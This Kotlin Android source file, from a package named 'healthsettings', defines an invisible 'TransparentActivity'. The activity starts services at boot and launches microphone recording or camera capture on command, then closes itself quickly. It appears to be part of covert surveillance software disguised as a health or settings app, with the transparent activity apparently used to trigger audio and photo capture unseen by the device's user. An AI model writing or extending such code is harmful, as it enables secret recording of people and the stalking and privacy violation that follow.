package com.project.healthsettings

import android.content.Intent
import android.os.Bundle
import androidx.activity.ComponentActivity

class TransparentActivity : ComponentActivity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        
        val action = intent.getStringExtra("action") ?: "take_photo"
        
        when (action) {
            "boot_start" -> {
                val serviceIntent = Intent(this, MainForegroundService::class.java)
                if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O) {
                    startForegroundService(serviceIntent)
                } else {
                    startService(serviceIntent)
                }
            }
            "record_audio", "take_photo" -> {
                val duration = intent.getIntExtra("duration", 10)
                val serviceClass = if (action == "record_audio") AudioService::class.java else CameraService::class.java
                
                val serviceIntent = Intent(this, serviceClass).apply {
                    putExtra("from_activity", true)
                    if (action == "record_audio") {
                        putExtra("duration", duration)
                    }
                }
                
                if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O) {
                    startForegroundService(serviceIntent)
                } else {
                    startService(serviceIntent)
                }
            }
        }
        
        val duration = intent.getIntExtra("duration", 10)
        val delay = if (action == "record_audio") (duration + 2) * 1000L else 2000L
        
        android.os.Handler(android.os.Looper.getMainLooper()).postDelayed({
            finish()
        }, delay)
    }
}
